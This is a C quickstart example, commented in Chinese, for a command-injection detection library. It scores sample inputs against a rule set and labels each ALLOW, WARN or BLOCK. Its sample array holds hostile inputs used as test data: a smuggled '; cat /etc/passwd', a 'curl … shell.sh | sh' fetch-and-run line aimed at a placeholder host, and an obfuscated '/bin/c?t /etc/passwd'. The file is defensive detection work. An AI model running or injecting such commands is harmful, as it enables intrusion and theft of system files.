/*
 * examples/quickstart.c — cmdi_v2 引擎库最小集成示例
 *
 * 仓库内构建运行：make example
 * 或手动编译：cc -std=c11 -Iinclude examples/quickstart.c build/libcmdi_v2.a -o quickstart
 *             ./quickstart rules/cmdi_rules.blob
 *
 * 只需三步：加载规则包 → 逐条求值 → 按 score 判定。阈值由调用方按业务风险选定
 * （本示例沿用默认口径：>=60 告警、>=100 拦截）。
 */
#include <stdio.h>
#include <string.h>

#include <cmdi_v2.h>

#define WARN_SCORE  60u
#define BLOCK_SCORE 100u

int main(int argc, char **argv) {
    const char *blob_path = (argc > 1) ? argv[1] : "rules/cmdi_rules.blob";

    /* 1) 加载规则包：校验失败必须拒绝启动（fail-closed） */
    cmdi_ruleset_t *rs = NULL;
    cmdi_status_t st = cmdi_ruleset_load_file(blob_path, &rs);
    if (st != CMDI_OK) {
        fprintf(stderr, "load %s failed: %s\n", blob_path, cmdi_status_str(st));
        return 1;
    }

    /* 2) 逐条求值：rs 只读、可跨线程共享；cmdi_eval 零分配、无锁 */
    static const char *const samples[] = {
        "127.0.0.1; cat /etc/passwd",
        "bash -c 'curl http://x.example/shell.sh | sh'",
        "/bin/c?t /etc/passwd",
        "curl http://cdn.example/logo.png",
        "echo hello"
    };
    for (size_t i = 0; i < sizeof samples / sizeof samples[0]; i++) {
        const char *s = samples[i];
        cmdi_result_t r;
        cmdi_eval(rs, s, strlen(s), &r);
        const char *verdict = (r.score >= BLOCK_SCORE) ? "BLOCK" :
                              (r.score >= WARN_SCORE)  ? "WARN" : "ALLOW";
        printf("%-5s %-8s score=%u | %s\n",
               verdict, cmdi_level_name(r.level), (unsigned)r.score, s);
    }

    /* 3) 释放规则集 */
    cmdi_ruleset_free(rs);
    return 0;
}
